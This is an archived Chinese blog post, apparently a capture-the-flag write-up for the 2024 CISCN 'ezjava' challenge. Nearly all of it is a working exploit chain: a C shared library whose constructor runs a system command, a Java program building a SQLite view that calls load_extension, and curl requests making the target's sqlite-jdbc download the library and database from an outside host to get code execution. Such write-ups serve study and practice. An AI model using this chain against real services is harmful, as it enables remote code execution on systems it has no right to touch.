---
title: 2024ciscn-ezjava
author: N1ght
blog_name: N1ght
blog_url: https://www.n1ght.cn/
source_url: https://www.n1ght.cn/2024/07/12/2024ciscn-ezjava
published_at: '2024-07-12'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- java
summary: 12345678910#include <stdio.h>#include <stdlib.h>void a() { system("cmd");}__attribute__((constructor)) void init()
  { a();} 静态编译so文件gcc -shared -o vulnso
license: 版权归原作者所有
content_hash: sha256:3611c9a0ceea6f1c9fcc4dfb4618f45444eff68568f71f0dc96a5f13e482e939
---

> **原文标题**：2024ciscn-ezjava
> **作者 / 博客**：N1ght（[N1ght](https://www.n1ght.cn/)）
> **原文链接**：<https://www.n1ght.cn/2024/07/12/2024ciscn-ezjava>
> **发布日期**：2024-07-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```c
#include <stdio.h>
#include <stdlib.h>

void a() {
    system("cmd");
}

__attribute__((constructor)) void init() {
    a();
}
```

静态编译so文件
gcc -shared -o vulnso.so -fPIC vulnso.c

![](./images/01.webp)

生成一个临时文件

```java
package com.example.jdbctest;

import java.io.File;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.Statement;

public class Gen {
    public static void main(String[] args) {

            try {
                String dbFile = "F:/poc.db";
                File file = new File(dbFile);
                Class.forName("org.sqlite.JDBC");    //保证lib文件夹中已导入相关的jdbc包
                Connection conn = DriverManager.getConnection("jdbc:sqlite:"+dbFile);//创建数据库连接
                System.out.println("Opened database successfully");

                String sql = "CREATE VIEW security as SELECT ( SELECT load_extension('/tmp/sqlite-jdbc-tmp-2133282111.db'));";  //向其中插入传入的三个参数
                PreparedStatement preStmt = conn.prepareStatement(sql);

                preStmt.executeUpdate();
                preStmt.close();
                conn.close();

            } catch (Exception e) {
                e.printStackTrace();
            }

    }
}
```

```sh
curl --header "Content-Type: application/json"  --request POST  --data '{"type": 3,"url": "jdbc:sqlite::resource:http://106.54.209.118/vulnso.so","tableName": "security"}' http://8.147.129.121:31442/jdbc/connect
curl --header "Content-Type: application/json"  --request POST  --data '{"type": 3,"url": "jdbc:sqlite::resource:http://106.54.209.118/poc.db","tableName": "security"}' http://8.147.129.121:31442/jdbc/connect
```

![](./images/02.webp)

由于

![](./images/03.webp)

这个hash是[http://106.54.209.118/poc.db卡了一段时间](http://106.54.209.118/poc.db%E5%8D%A1%E4%BA%86%E4%B8%80%E6%AE%B5%E6%97%B6%E9%97%B4)
依次执行上面的poc.db和vulnso.so

![](./images/04.webp)
